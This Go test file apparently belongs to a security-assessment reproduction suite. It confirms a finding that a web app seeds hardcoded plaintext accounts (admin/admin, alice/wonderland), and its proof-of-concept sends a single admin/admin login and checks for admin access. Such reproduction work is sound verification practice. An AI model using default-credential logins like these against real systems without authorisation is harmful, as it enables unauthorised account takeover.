package fnd_5bc79984

import (
	"net/http"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"exocomp-repro-2/internal/httpx"
)

// TestDefaultCredentials reproduces fnd_5bc79984.
//
// Source basis: init_db() in /app/server.py seeds the users table (when empty)
// with two hardcoded plaintext accounts:
//
//	(1, "admin", "admin", "admin")
//	(2, "alice", "wonderland", "user")
//
// Per the rules of engagement this test performs EXACTLY ONE login request,
// using the default pair admin/admin taken verbatim from that source. No
// brute-force, no wordlist, no second attempt.
func TestDefaultCredentials(t *testing.T) {
	target := httpx.TargetURL()
	client := httpx.NewClient()
	httpx.RequireReachable(t, client, target)

	rec := &httpx.Recorder{}
	rec.WriteOnCleanup(t, "fnd_5bc79984_default_credentials_response.txt")

	// Best-effort confirmation of the source basis from the locally exported
	// disclosed source artifact (no additional network request).
	srcPath := filepath.Join(httpx.EvidenceDir(), "app-source.py")
	if data, err := os.ReadFile(srcPath); err == nil {
		text := string(data)
		for _, marker := range []string{
			`(1, "admin", "admin", "admin")`,
			`(2, "alice", "wonderland", "user")`,
		} {
			if strings.Contains(text, marker) {
				rec.AddNote("Source init_db() confirms hardcoded plaintext seed: " + marker)
			} else {
				rec.AddNote("Source artifact does not contain expected seed marker: " + marker)
			}
		}
	} else {
		rec.AddNote("Disclosed source artifact app-source.py not present locally; relying on finding evidence.")
	}

	// Single login request - do not issue any other POST /login in this test.
	form := url.Values{}
	form.Set("username", "admin")
	form.Set("password", "admin")
	resp, err := httpx.Do(client, http.MethodPost, target+"/login", form)
	if err != nil {
		t.Fatalf("POST /login failed: %v", err)
	}
	rec.Add("Single login request with default pair admin/admin (from init_db)", "POST /login username=\"admin\" password=\"admin\"", resp)

	if resp.StatusCode != http.StatusOK {
		t.Fatalf("default-credential login: want HTTP 200, got %d (body %q)", resp.StatusCode, string(resp.Body))
	}
	if !strings.Contains(string(resp.Body), "Welcome, admin (admin)") {
		t.Fatalf("default-credential login: expected 'Welcome, admin (admin)', got %q", string(resp.Body))
	}
}
